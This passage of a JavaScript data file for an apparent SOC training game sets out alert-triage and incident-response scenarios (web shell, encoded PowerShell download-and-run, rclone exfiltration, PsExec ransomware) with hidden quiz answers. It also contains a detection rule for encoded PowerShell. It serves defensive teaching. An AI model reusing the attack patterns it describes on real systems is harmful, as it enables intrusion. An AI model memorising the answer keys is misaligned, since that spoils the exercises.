    {label:'How should the upload page be fixed?',choices:['Require an admin login, accept only real images, and store uploads where PHP can not run','Rename the uploads folder','Block 192.0.2.140 and call it fixed','Turn the shop off at night'],ok:'Right. Blocking one IP does nothing: the next attacker uses another.'}],
 chips:['cat ~/callout.txt','ls -la uploads','cat uploads/img_2291.php','cat admin/upload.php','edr hosts','edr timeline shop-web-01','edr files shop-web-01','edr quarantine shop-web-01 '],
 hints:['Access tab: set Count by to Client IP. One address made dozens of odd requests around 03:10.','Filter ip==192.0.2.140 && path contains uploads. Which file does it call, and with which cmd first?','Remove it: edr quarantine shop-web-01 /var/www/shop/uploads/img_2291.php','cat admin/upload.php in the Terminal shows why the upload worked.'],
 learn:'A web shell is a script an attacker uploads so the web server runs their commands. Access logs show it: a scan, an upload, then requests with cmd= parameters. Quarantine the shell, rotate every secret it could read, and fix the upload: require a login, accept only real images and keep uploads where scripts can not run.'},

/* ---------- Triage 4: encoded PowerShell ---------- */
{id:'soc-tri4',track:'soc',type:'tri',v:4,code:'BT-0604',name:'Suspicious PowerShell on a workstation',site:'Beacon Tower',client:SOC_LEAD,tx:103,ty:38.5,cash:380,xp:80,rep:8,tools:['siem','term'],user:'analyst',host:'beacon-soc-14',
 brief:'Tidewater Print, home of the noisy printer, now sends its endpoint alerts to Beacon. Three PowerShell alerts are queued. One hides its command in base64. Decode it before you judge.',
 scope:'Shift ticket BT-0604. In scope: the Tidewater Print alerts and the evidence files exported to your analyst terminal. Signed by Rhea Castellanos.',
 objective:'Triage the three alerts and decode what the hidden command does.',
 tip:'Use the Terminal to read the evidence: base64 -d decodes the hidden command.',
 fs:D({'a2401-cmdline.txt':F('Process:   powershell.exe (PID 6120)\nParent:    WINWORD.EXE (PID 5904), document Proof_v3.docm from an email\nUser:      TIDEWATER\\mia.lo on TP-WS-03\nCommand line:\npowershell.exe -nop -w hidden -enc '+TP_B64),'a2401.b64':F(TP_B64),
  'a2402-script.txt':F('# Install-PrinterDrivers.ps1\n# Tidewater Print IT. Installs approved print drivers on TP-PRN-SRV.\n# Run by the scheduled task PrinterDriverUpdate (CHG-5120) as svc-deploy.\n...\n# Signature block: valid, signed by Tidewater Print Co. IT'),
  'a2403-cmdline.txt':F('Process:   powershell.exe (PID 8812) on TP-WS-07, user gbrandt\nCommand line:\npowershell.exe -Command "Import-Csv jobs.csv | Export-Csv weekly.csv -Encoding UTF8 -NoTypeInformation"'),
  rules:D({'encoded-powershell.yml':F("title: Encoded PowerShell command\nlogsource: process_creation (Windows)\ndetection:\n  selection:\n    Image|endswith: '\\powershell.exe'\n    CommandLine|contains: '-enc'\n  condition: selection\nlevel: high")})}),
 siem:{title:'Beacon SOC · endpoint queue',sub:'Client: Tidewater Print Co.',alerts:[
  {id:'A-2401',sev:'High',time:'09:12',rule:'Encoded PowerShell command',ent:'TP-WS-03 · mia.lo',f:{'Host':'TP-WS-03','User':'mia.lo','Parent process':'WINWORD.EXE (Proof_v3.docm, opened from an email)','Command line':'powershell.exe -nop -w hidden -enc SQBFAFgA... (full text in a2401-cmdline.txt)'},v:'tp',
   ok:'True positive. A Word document started hidden PowerShell that downloads a script from 198.51.100.99 and runs it in memory. Isolate TP-WS-03 and find out what a.ps1 did.',
   no:{bp:'Is there an approved change for this? No, and Word has no business starting hidden PowerShell.',fp:'Decode it first: base64 -d a2401.b64 in the Terminal. It is a real download-and-run command.'}},
  {id:'A-2402',sev:'Medium',time:'03:00',rule:'PowerShell script run from a network share',ent:'TP-PRN-SRV · svc-deploy',f:{'Host':'TP-PRN-SRV (print server)','User':'svc-deploy','Script':'\\\\tp-fs01\\it\\scripts\\Install-PrinterDrivers.ps1','Signature':'valid: Tidewater Print Co. IT','Started by':'scheduled task PrinterDriverUpdate'},v:'bp',
   ok:'Benign positive. A signed IT script, run by the deploy account from the scheduled task approved in CHG-5120. Real PowerShell, expected and approved.',
   no:{tp:'Check the Context box: CHG-5120 approved this scheduled task, and the script is signed by Tidewater IT.',fp:'The rule did catch a script run from a share, which is what it looks for. It is approved, so it is benign rather than false.'}},
  {id:'A-2403',sev:'Low',time:'10:40',rule:'Base64 or encoded command in PowerShell',ent:'TP-WS-07 · gbrandt',f:{'Host':'TP-WS-07','User':'gbrandt','Command line':'powershell.exe -Command "Import-Csv jobs.csv | Export-Csv weekly.csv -Encoding UTF8 -NoTypeInformation"','Matched text':'-Enc (inside -Encoding)'},v:'fp',
   ok:'False positive. Nothing is encoded: the rule matched the letters -enc inside -Encoding UTF8. Tune the rule.',
   no:{tp:'Read the command line: it only converts a CSV file. Nothing is encoded or downloaded.',bp:'Benign positive would mean the rule caught real encoded PowerShell that was approved. Here nothing is encoded: the rule matched -Encoding by mistake.'}}],
  ctx:[{h:'Approved changes',items:['CHG-5120: nightly printer driver update, scheduled task on TP-PRN-SRV at 03:00, account svc-deploy']},{h:'Detection rule',items:['Encoded PowerShell: powershell.exe with a command line that contains "-enc". See rules/encoded-powershell.yml in the Terminal.']}]},
 q:[{label:'Triage A-2401: encoded command',flag:'verdict:A-2401',how:'Alerts: decode it in the Terminal, then pick a verdict.',done:'True positive'},
    {label:'Triage A-2402: script from a share',flag:'verdict:A-2402',how:'Alerts: check the Context box.',done:'Benign positive (CHG-5120)'},
    {label:'Triage A-2403: -Encoding',flag:'verdict:A-2403',how:'Alerts: read the command line closely.',done:'False positive (rule matched -Encoding)'},
    {label:'URL the hidden command downloads',ph:'URL',check:a=>a.replace(/^https?:\/\//,'')==='198.51.100.99/a.ps1',ok:'Right. DownloadString fetches a.ps1 and IEX runs it straight from memory.'},
    {label:'Document that started the PowerShell',ph:'file name',check:['proof_v3.docm','proof_v3'],ok:'Yes: Proof_v3.docm, a macro document from an email.'},
    {label:'How should the rule behind A-2403 change?',choices:['Match -enc and -EncodedCommand only as whole parameters, not as letters inside -Encoding','Delete the rule','Only alert at night','Ignore gbrandt forever'],ok:'Right. Tune the rule so it matches the real parameter. Deleting it would have hidden A-2401 too.'}],
 chips:['ls','cat a2401-cmdline.txt','base64 -d a2401.b64','cat a2402-script.txt','cat a2403-cmdline.txt','cat rules/encoded-powershell.yml'],
 hints:['In the Terminal, run base64 -d a2401.b64 to read the hidden command.','IEX runs whatever DownloadString fetches. The URL is inside the quotes.','A-2402 matches CHG-5120 in the Context box.','Read A-2403 and rules/encoded-powershell.yml: the rule matches -enc anywhere, even inside -Encoding.'],
 learn:'Attackers hide PowerShell with -EncodedCommand (base64 of UTF-16LE text): decode it before you judge. Word starting PowerShell is a classic macro attack. Approved, signed admin scripts make benign alerts, and rules that match substrings like -enc inside -Encoding make false positives: tune them, do not delete them.'},

/* ---------- Callout 4: insider ---------- */
{id:'soc-ir4',track:'soc',type:'ir',v:4,callout:1,strict:1,code:'IR-0614',name:'Insider copying files',site:'Halvern Mutual',client:'Ruth Okonkwo, head of HR',tx:81,ty:20.5,cash:400,xp:80,rep:8,tools:['logs','term','chat'],user:'responder',host:'beacon-edr',
 brief:'Halvern Mutual\'s HR head called the SOC. A claims analyst who resigned last week may be taking client files with him. Find out what left, preserve the evidence and cut his access at the right moment.',
 scope:'Case HM-0614. In scope: Halvern Mutual audit logs, the EDR console for Halvern Mutual hosts, and the account t.varga only. Do not contact the employee. Account actions need HR approval. Signed by Ruth Okonkwo.',
 objective:'Prove what was taken, preserve evidence, then disable the account with HR\'s approval.',
 tip:'Audit tab first: who did something unusual after hours on Tuesday?',
 cmds:{edr:edrCmd(HM_EDR),acct:a=>{const [sub,u]=a.map(x=>String(x||'').toLowerCase());
  if(!sub||sub==='help')return{out:'acct show <user>\nacct disable <user>'};
  if(!u)return{out:`usage: acct ${sub} <user>`,err:true};
  if(!['t.varga','m.lind','j.osei','k.wu','p.dahl','r.okonkwo'].includes(u))return{out:`acct: no such user ${u}`,err:true};
  if(u!=='t.varga')return{out:strike(`Out of scope: case HM-0614 covers t.varga only, not ${u}.`),err:true,scope:true};
  if(sub==='show')return{out:`user: t.varga (Tomas Varga, claims analyst)\nstatus: ${SH.job.st.dis?'DISABLED':'active'}\nresigned: Dec 4 · last day: Dec 11 · manager: m.lind`};
  if(sub!=='disable')return{out:`acct: unknown action ${sub}. Try acct help.`,err:true};
  if(!hasFlag('hr_ok')){wrongTry();return{out:'Not yet. Disabling the account before HR and Legal are ready can tip him off and hurt the case. Call HR first (Call tab).',err:true}}
  SH.job.st.dis=1;flag('disabled');return{out:'t.varga disabled. Sessions revoked; VPN, email and file access removed.',ok:1}}},
 fs:D({'case.txt':F('Case HM-0614 · Halvern Mutual\nReported by: Ruth Okonkwo (HR)\nConcern: Tomas Varga (t.varga, claims analyst) resigned Dec 4 to join a competitor. His manager saw him stay late on Tuesday.\nRules: do not contact him. Preserve evidence. HR and Legal decide on account actions.'),
  'policy.txt':F('Insider investigations\n1. Preserve evidence first: forensic collection with chain of custody.\n2. Never confront or contact the employee.\n3. Report facts to HR and Legal. They decide what happens and when.\n4. Remove access at the moment HR and Legal agree.')}),
 logs:{tab:'Audit',title:'File, USB and web audit · halvernmutual.hb',sub:'Mon Dec 8 and Tue Dec 9',unit:'events',ph:'user==t.varga && action==usb_copy',
  cols:[{k:'time',l:'Time'},{k:'user',l:'User'},{k:'host',l:'Host'},{k:'action',l:'Action'},{k:'target',l:'Target'},{k:'detail',l:'Detail'}],stat:['user','action','host'],rows:HM_AUDIT},
 chat:{tab:'Call',title:'Call with HR and Legal',sub:'Ruth Okonkwo (HR) · Ben Achterberg (Legal)',who:'Ruth Okonkwo (HR)',mentor:'Rhea (SOC lead)',start:'a',nodes:{
  a:{sys:['Conference call. Ruth Okonkwo (HR) and Ben Achterberg (Legal) are on the line.'],npc:['Thanks for picking this up. What have you found on Tomas?'],
   opts:[{t:'I will call Tomas and ask him to explain.',bad:'Never contact the person yourself. It can tip them off, put you at risk and damage the case. HR and Legal handle the people side.'},
    {t:'Let\'s wipe his laptop now so the files are gone.',bad:'Wiping destroys the evidence HR and Legal need. Preserve first, always.'},
    {t:'On Tuesday evening he copied 214 claim files to a USB stick and uploaded a 180 MB zip to boxdrop.hb. The evidence is preserved.',need:'collect:hm-ws-31',needMsg:'Collect the evidence before you report it: edr collect hm-ws-31 in the Terminal. Logs roll over and people delete things.',go:'b'}]},
  b:{npc:['That matches what his manager saw. Legal is happy with the evidence package.','We meet him in ten minutes. Disable his account now, so he can not log in or copy more once the meeting starts.'],flag:'hr_ok',
   opts:[{t:'Disabling t.varga now. The evidence package and its hash are in the case file.',go:'c'}]},
  c:{npc:['Thank you. We will take it from here.'],endText:'Call ended. Disable the account in the Terminal: acct disable t.varga'}}},
 q:[{label:'User who took the files',ph:'user',check:['t.varga','tvarga','tomas varga'],ok:'Right: t.varga, who resigned on Dec 4.'},
    {label:'Files he copied to USB',ph:'number',check:['214'],ok:'Yes: 214 claim files in 12 minutes.'},
    {label:'Personal cloud site the zip went to',ph:'domain',check:a=>socHost(a)==='boxdrop.hb',ok:'Right: boxdrop.hb, personal storage, not the company cloud.'},
    {label:'Preserve the evidence',flag:'collect:hm-ws-31',how:'Terminal: edr collect <host>',done:'Triage package collected'},
    {label:'Get HR\'s go-ahead',flag:'hr_ok',how:'Call tab: report the facts.',done:'HR and Legal approved'},
    {label:'Disable the account',flag:'disabled',how:'Terminal: acct disable t.varga',done:'t.varga disabled'}],
 chips:['cat case.txt','cat policy.txt','edr hosts','edr timeline hm-ws-31','edr collect hm-ws-31','acct show t.varga','acct disable t.varga'],
 hints:['Audit tab: set Count by to User, then look for activity after 18:00 on Tuesday.','Filter user==t.varga && action==usb_copy and read the count.','Collect evidence before anything else: edr collect hm-ws-31 in the Terminal.','Then report on the Call tab, and disable the account with acct disable t.varga.'],
 learn:'Insider cases are legal cases. Preserve evidence quietly first (forensic collection, chain of custody), report facts to HR and Legal, and let them decide what happens. Never confront the person or wipe anything. Then cut access at the agreed moment.'},

/* ---------- Triage 5: data leaving at night ---------- */
{id:'soc-tri5',track:'soc',type:'tri',v:5,code:'BT-0605',name:'Data leaving at 3 AM',site:'Beacon Tower',client:SOC_LEAD,tx:103,ty:38.5,cash:420,xp:85,rep:8,tools:['siem','logs'],
 brief:'Old Town Clinic, where you once fixed the firewall, joined Beacon\'s night watch. Three data-movement alerts fired overnight. One of them may be patient records leaving the building.',
 scope:'Shift ticket BT-0605. In scope: read-only access to the Old Town Clinic SIEM workspace (alerts and network flows). Signed by Rhea Castellanos.',
 objective:'Triage the three alerts and identify the tool and destination of the real one.',
 tip:'Pivot to the flows and count by host. Compare every destination with the Context box.',
 siem:{title:'Beacon SOC · night queue',sub:'Client: Old Town Clinic',alerts:[
  {id:'A-2501',sev:'High',time:'03:41',rule:'Large upload at night to a new destination',ent:'OTC-REC-01 → 203.0.113.140 · about 4.2 GB',f:{'Host':'OTC-REC-01 (patient records server)','Destination':'203.0.113.140:443, first seen tonight','Volume':'about 4.2 GB in 40 minutes','Window':'03:02 to 03:41'},
   pivot:['host==OTC-REC-01','dst==203.0.113.140'],v:'tp',ok:'True positive. A records server should never push gigabytes to a never-seen host at 3 AM, and rclone is a favourite tool for stealing data. Escalate now: this may be a breach of patient records.',
   no:{bp:'Is 203.0.113.140 the approved backup destination? The Context box says the backup goes to 198.51.100.200 from OTC-BKP-01.',fp:'Nothing misfired: 4.2 GB really left the records server for an outside host.'}},
  {id:'A-2502',sev:'Medium',time:'02:30',rule:'Large upload at night',ent:'OTC-BKP-01 → 198.51.100.200 · about 38 GB',f:{'Host':'OTC-BKP-01 (backup server)','Destination':'198.51.100.200:443 (vault.keepsafe-backup.hb)','Process':'KeepsafeAgent.exe','Window':'01:00 to 02:30, every night'},
   pivot:['host==OTC-BKP-01'],v:'bp',ok:'Benign positive. This is the approved nightly offsite backup to Keepsafe. Real, large and expected.',
   no:{tp:'Check the Context box: the nightly Keepsafe backup from OTC-BKP-01 to 198.51.100.200 is approved.',fp:'The upload really happened, and it is large and at night, just as the rule says. It is approved, so it is benign.'}},
  {id:'A-2503',sev:'Low',time:'22:25',rule:'Upload to a rare external destination',ent:'OTC-WS-02 → 10.60.0.5 · about 1.1 GB',f:{'Host':'OTC-WS-02','Destination':'10.60.0.5:445 (SMB, nb-fs01.otclinic.hb)','Rule logic':'anything outside 10.20.0.0/16 counts as external'},
   pivot:['host==OTC-WS-02'],v:'fp',ok:'False positive. 10.60.0.5 is the clinic\'s own Northside branch file server, over the site-to-site VPN. The rule still thinks only 10.20.0.0/16 is internal. Add 10.60.0.0/16 to its internal list.',
   no:{tp:'10.60.0.5 is a private address, and Network ranges in the Context box list 10.60.0.0/16 as the new Northside branch.',bp:'The rule calls this traffic external, and it is not: the destination is the clinic\'s own branch. The rule is wrong, so it is a false positive.'}}],
  ctx:[{h:'Approved activity',items:['Nightly offsite backup: OTC-BKP-01 to Keepsafe Backup (198.51.100.200), 01:00 to 03:00']},{h:'Network ranges',items:['Main site: 10.20.0.0/16','Northside branch: 10.60.0.0/16, linked by site-to-site VPN since Nov 18']},{h:'Assets',items:['OTC-REC-01: patient records server','OTC-BKP-01: backup server']}]},
 logs:{tab:'Flows',title:'Network flows · otclinic.hb',sub:'Dec 8 22:00 to Dec 9 07:00',unit:'flows',ph:'host==OTC-REC-01  ·  dst==203.0.113.140',
  cols:[{k:'time',l:'Start'},{k:'host',l:'Host'},{k:'process',l:'Process'},{k:'dst',l:'Destination'},{k:'dport',l:'Port'},{k:'domain',l:'Domain'},{k:'mb',l:'MB out'}],
  alias:{src:['host'],dest:['dst'],dest_ip:['dst'],dest_port:['dport'],bytes_out:['mb'],app:['process']},stat:['host','dst','process','domain'],rows:OTC_FLOWS},
 q:[{label:'Triage A-2501: records server upload',flag:'verdict:A-2501',how:'Alerts: open it and pick a verdict.',done:'True positive'},
    {label:'Triage A-2502: backup server upload',flag:'verdict:A-2502',how:'Alerts: check the Context box.',done:'Benign positive (nightly backup)'},
    {label:'Triage A-2503: upload to 10.60.0.5',flag:'verdict:A-2503',how:'Alerts: check Network ranges.',done:'False positive (rule out of date)'},
    {label:'Program that sent the data from OTC-REC-01',ph:'process',check:['rclone.exe','rclone'],ok:'Right: rclone.exe, a file sync tool attackers love for stealing data.'},
    {label:'Domain the data went to',ph:'domain',check:a=>['files-mirror.hb','sync.files-mirror.hb'].includes(socHost(a)),ok:'Yes: sync.files-mirror.hb, seen for the first time tonight.'},
    {label:'What should happen first?',choices:['Isolate OTC-REC-01, block 203.0.113.140 and start the incident process: patient records may have been taken','Wait until morning and ask the night cleaner','Delete rclone.exe and close the alert','Restart the records server'],ok:'Right. Contain first, then the incident process takes over, including the legal duty to report a health data breach.'}],
 hints:['Open A-2501 and pivot: host==OTC-REC-01. Look at the Process and Domain columns.','Set Count by to Host to see who sent the most flows.','The Keepsafe backup is approved in the Context box.','10.60.0.5 is a private address. Check Network ranges.'],
 learn:'Exfiltration often hides at night: big uploads to new destinations, by tools like rclone. Compare against approved jobs, like backups, and the real network map. A rule with an out-of-date idea of "internal" makes false positives until you update it.'},

/* ---------- Callout 5: ransomware outbreak ---------- */
{id:'soc-ir5',track:'soc',type:'ir',v:5,callout:1,strict:1,code:'IR-0615',name:'Ransomware outbreak at a logistics firm',site:'Tidelock Logistics',client:'Ivo Brandt, IT director',tx:103,ty:110.5,cash:450,xp:90,rep:9,tools:['term','cfg'],user:'responder',host:'beacon-edr',
 brief:'Tidelock Logistics is going dark: dispatch PCs and the file server are encrypting at once. Contain every infected host, find how the attacker got in and shut the door behind them.',
 scope:'Incident IR-0615. In scope: Tidelock hosts (tl-*) through the EDR console, Tidelock accounts, and the TL-EDGE-01 VPN and DNS settings. Do not isolate tl-dc-01 without Ivo Brandt\'s approval. Other clients\' hosts are out of scope. Signed by Ivo Brandt.',
 objective:'Isolate every compromised host, kill the attacker\'s access and find patient zero.',
 tip:'edr hosts lists every machine. Contain fast, but only what is compromised.',
 cmds:{edr:edrCmd(TL_EDR),acct:a=>{const [sub,u]=a.map(x=>String(x||'').toLowerCase());const known=['adm.kline','ivo.brandt','dispatch1','dispatch2','dispatch3','accounts1','accounts2','driverdesk','warehouse1','warehouse2','svc-files','svc-dispatch'];
  if(!sub||sub==='help')return{out:'acct show <user>\nacct disable <user>'};if(!u)return{out:`usage: acct ${sub} <user>`,err:true};
  if(!known.includes(u))return{out:strike(`Out of scope: ${u} is not a Tidelock account.`),err:true,scope:true};
  if(sub==='show')return{out:u==='adm.kline'?`user: adm.kline (IT admin account of Kim Kline)\nstatus: ${SH.job.st.dis?'DISABLED':'active'}\ngroups: Domain Admins, VPN Users\nlast VPN sign-in: 01:12 from 203.0.113.77 (password only)`:`user: ${u}\nstatus: active\nno unusual activity`};
  if(sub!=='disable')return{out:`acct: unknown action ${sub}. Try acct help.`,err:true};
  if(u!=='adm.kline'){wrongTry();return{out:`No sign that ${u} is compromised. Disabling it only stops someone working.`,err:true}}
  SH.job.st.dis=1;flag('disabled');return{out:'adm.kline disabled. Sessions revoked, VPN access removed. Kim gets a new admin account once the incident is over.',ok:1}}},
 fs:D({'callout.txt':F('Callout IR-0615 · Tidelock Logistics · 02:05\nCaller: Ivo Brandt\n"Dispatch screens are full of .tdl files and the shared drives are dying. Trucks are waiting."\nIncident order: contain compromised hosts. tl-dc-01 only with my approval.'),
  'network.txt':F('Tidelock network\n10.70.0.0/24      servers and office PCs\n10.70.200.0/24    VPN pool (remote access)\nTL-EDGE-01        VPN and DNS filter (Edge tab)')}),
 cfg:{tab:'Edge',title:'TL-EDGE-01 · VPN and DNS filter',sub:'Tidelock Logistics perimeter',
  groups:[{t:'Remote access VPN',f:[{k:'vpnmfa',l:'Require MFA for VPN sign-in',type:'tog',v:false,h:'Right now a password alone gets anyone in.'}]},
   {t:'DNS filter',f:[{k:'dns',l:'Blocked domains (comma separated)',type:'txt',v:'',ph:'example.hb, other.hb'}]}],
  validate:C=>/(^|[\s,])(tidelock\.hb|tidelocklogistics\.hb)($|[\s,])/i.test(C.v.dns||'')?'That is Tidelock\'s own domain. Blocking it breaks their mail and web.':''},
 q:[{label:'Isolate every compromised host',flag:'contained',how:'Terminal: edr isolate each high-risk host',done:'5 hosts isolated'},
    {label:'Patient zero: first host the attacker reached',ph:'host',check:['tl-jump-01'],ok:'Right: the jump server, through RDP from the VPN.'},
    {label:'Account the attacker used',ph:'user',check:['adm.kline','tidelock\\adm.kline'],ok:'Yes: adm.kline, a Domain Admin account with VPN access and no MFA.'},
    {label:'Tool that pushed the ransomware to other hosts',ph:'tool',check:a=>/^psexec(64)?(\.exe)?$/.test(a)||a==='psexesvc',ok:'Right: PsExec, a real admin tool turned against them. That is called living off the land.'},
    {label:'Disable the attacker\'s account',flag:'disabled',how:'Terminal: acct disable <user>',done:'adm.kline disabled'},
    {label:'Shut the way in and the call home',flag:'edge',how:'Edge tab: VPN MFA on, block the attacker\'s domain, Apply.',test:C=>C.v.vpnmfa&&String(C.v.dns||'').split(/[\s,;]+/).map(x=>socHost(x).toLowerCase().replace(/\.$/,'')).includes('sync-tidelock.hb'),done:'VPN MFA on, sync-tidelock.hb blocked'},
    {label:'Who needs to hear about this now?',choices:['Leadership, legal and the cyber insurer, as the incident response plan says','Nobody until it is fixed','Only the IT team','The press, first'],ok:'Right. Early escalation lets legal, the insurer and leadership act while you contain.'}],
 chips:['cat callout.txt','edr hosts','edr timeline tl-jump-01','edr procs tl-jump-01','edr net tl-ws-03','edr isolate ','acct show adm.kline'],
 hints:['Run edr hosts. Five hosts show HIGH risk: isolate every one of them.','edr timeline tl-jump-01 shows how the attacker got in and which account they used.','acct disable adm.kline. Then the Edge tab: VPN MFA on, and block the domain from edr net tl-ws-03.','Do not isolate tl-dc-01: the incident order needs Ivo\'s approval first.'],
 learn:'In an outbreak, contain fast and wide: isolate every compromised host, kill the attacker\'s account and their way in (here a VPN with no MFA), and block their command and control. Escalate early to leadership, legal and the insurer, and find patient zero so you close the door they came through.'},

/* ---------- certification day ---------- */
{id:'soc-cert',cert:1,track:'soc',code:'HB-CERT-S',name:'Certification day: SOC',site:'Cyber Range',client:'Halvern Bay Cyber Range',tx:103,ty:56.5,cash:1500,xp:250,rep:25,pass:75,tools:['exam','siem','logs'],
 brief:'A practice shift in the style of CySA+ and SC-200 questions: ten scenario questions and three hands-on lab tasks on a live queue. Your score is the share you get right on the first try, and the pass mark is 75%. Practice only: it is not linked to any real exam.',
 scope:'Practice shift HB-CERT-S. In scope: the Cyber Range lab queue and its sign-in logs. Signed by the Cyber Range proctor.',
 objective:'Score 75% or more on first tries.',
 tip:'Answer in the Exam tab. The lab tasks use the Alerts and Logs tabs.',
 exam:{title:'SOC practice exam',note:'Your score counts answers that are right on the first try. A wrong pick stays open, so you still learn the right answer.'},
 siem:{title:'Cyber Range · lab queue',sub:'Client: Harbor Freight Co. (practice tenant)',alerts:[
  {id:'C-01',sev:'High',time:'01:05',rule:'Password spray: one IP, many accounts',ent:'198.51.100.77 → 15 accounts',f:{'Source IP':'198.51.100.77 (hosting provider)','Accounts tried':'15','Result':'14 failed, 1 succeeded'},pivot:['ip==198.51.100.77'],v:'tp',ok:'True positive: a spray with one success.',no:{bp:'No approved change covers 198.51.100.77.',fp:'The rule caught a real spray.'}},
  {id:'C-02',sev:'Medium',time:'02:10',rule:'PsExec used on a server',ent:'FIN-SRV-02 · svc-patch',f:{'Host':'FIN-SRV-02','User':'svc-patch','Window':'during CHG-9001, monthly patching'},v:'bp',ok:'Benign positive: approved patching with an admin tool.',no:{tp:'Check the Context box: CHG-9001 covers svc-patch using PsExec tonight.',fp:'PsExec really ran. It was approved, so it is benign.'}}],
  ctx:[{h:'Approved changes',items:['CHG-9001: monthly patching by svc-patch with PsExec, Dec 10 01:00 to 04:00']}]},
 logs:{tab:'Logs',title:'SigninLogs · harborfreight.hb',sub:'practice data',unit:'sign-ins',ph:'ip==198.51.100.77  ·  or KQL',cols:SIGNIN_COLS,alias:SIGNIN_ALIAS,fields:SIGNIN_FIELDS,labels:{client:'Client',dev:'Device'},stat:['ip','user','result'],rows:CERT_SIGNINS},
 q:[{exam:1,short:'Sign-in log source',label:'Which log shows a user\'s cloud sign-ins, with IP address and MFA result?',choices:['The identity provider\'s sign-in logs','Web server access logs','DHCP lease logs','Printer logs'],ok:'Identity sign-in logs (like Entra ID SigninLogs) carry the user, IP, app, result and MFA details.'},
    {exam:1,short:'Approved pentest alert',label:'An alert fired, and the activity turned out to be an approved penetration test. How do you classify it?',choices:['Benign positive','False positive','True positive','False negative'],ok:'The detection was right and the activity was real, but it was approved: benign.'},
    {exam:1,short:'False negative',label:'What is a false negative?',choices:['A real attack that no alert caught','An alert for something harmless','An alert that was closed too early','An alert with no owner'],ok:'False negatives are the dangerous ones: you never see them. Threat hunting looks for them.'},
    {exam:1,short:'Spraying in ATT&CK',label:'Password spraying belongs to which MITRE ATT&CK tactic?',choices:['Credential Access','Exfiltration','Impact','Discovery'],ok:'Password spraying is technique T1110.003, under Credential Access.'},
    {exam:1,short:'Ransomware first step',label:'Ransomware is spreading through an office. What comes first?',choices:['Contain: isolate the affected hosts','Restore from backup','Write the lessons-learned report','Pay the ransom'],ok:'Contain first, so the damage stops growing. Eradicate and recover next.'},
    {exam:1,short:'KQL failed sign-ins',label:'Which KQL line keeps only failed sign-ins in SigninLogs?',choices:['| where ResultType != "0"','| summarize count() by ResultType','| project ResultType','| sort by ResultType'],ok:'ResultType "0" means success, so anything else is a failure.'},
    {exam:1,short:'SOAR playbooks',label:'What is the main benefit of a SOAR playbook?',choices:['It automates repeatable response steps, like isolating a host or disabling an account','It replaces the need for logs','It encrypts alerts','It writes detection rules by itself'],ok:'Automation makes routine response fast and consistent, so analysts can focus on judgment.'},
    {exam:1,short:'Beaconing',label:'A host contacts the same outside server every 60 seconds with small, regular requests. What does that usually suggest?',choices:['Beaconing: malware checking in with its command and control server','A backup job','A user browsing the web','A printer looking for drivers'],ok:'Regular timing and small size are the hallmarks of a C2 beacon. Check the destination and the process.'},
    {exam:1,short:'Why preserve evidence',label:'Why preserve evidence before you wipe an infected host?',choices:['To find the root cause and support legal or insurance needs','Because wiping is not allowed','To make the host faster','So the user keeps their wallpaper'],ok:'Without evidence you can not prove what happened, close the way in, or support a claim.'},
    {exam:1,short:'Pyramid of Pain',label:'On the Pyramid of Pain, which indicator is easiest for an attacker to change?',choices:['A file hash','Their tactics, techniques and procedures (TTPs)','The tools they rely on','Network and host artifacts'],ok:'Changing one byte changes a hash. TTPs are the hardest to change, so detecting behavior hurts attackers most.'},
    {short:'Lab: triage C-01',label:'Lab task 1: triage alert C-01',flag:'verdict:C-01',how:'Alerts tab: open C-01 and pick a verdict.',done:'True positive'},
    {short:'Lab: triage C-02',label:'Lab task 2: triage alert C-02',flag:'verdict:C-02',how:'Alerts tab: check the Context box.',done:'Benign positive'},
    {short:'Lab: count failures',label:'Lab task 3: failed sign-ins from 198.51.100.77',ph:'number',check:['14'],ok:'Right: 14 failures and one success (r.hale).'}],
 hints:['Read every choice before you pick: one is right, and the others are common mistakes.','Lab tasks: open each alert in the Alerts tab and read the Context box.','For the count, filter ip==198.51.100.77 && result==Failure in the Logs tab.'],
 learn:'CySA+ and SC-200 style questions mix concepts (verdicts, ATT&CK, the incident lifecycle, the Pyramid of Pain) with hands-on triage and queries. Practising both until they are automatic is what makes exam day calm.'}]);
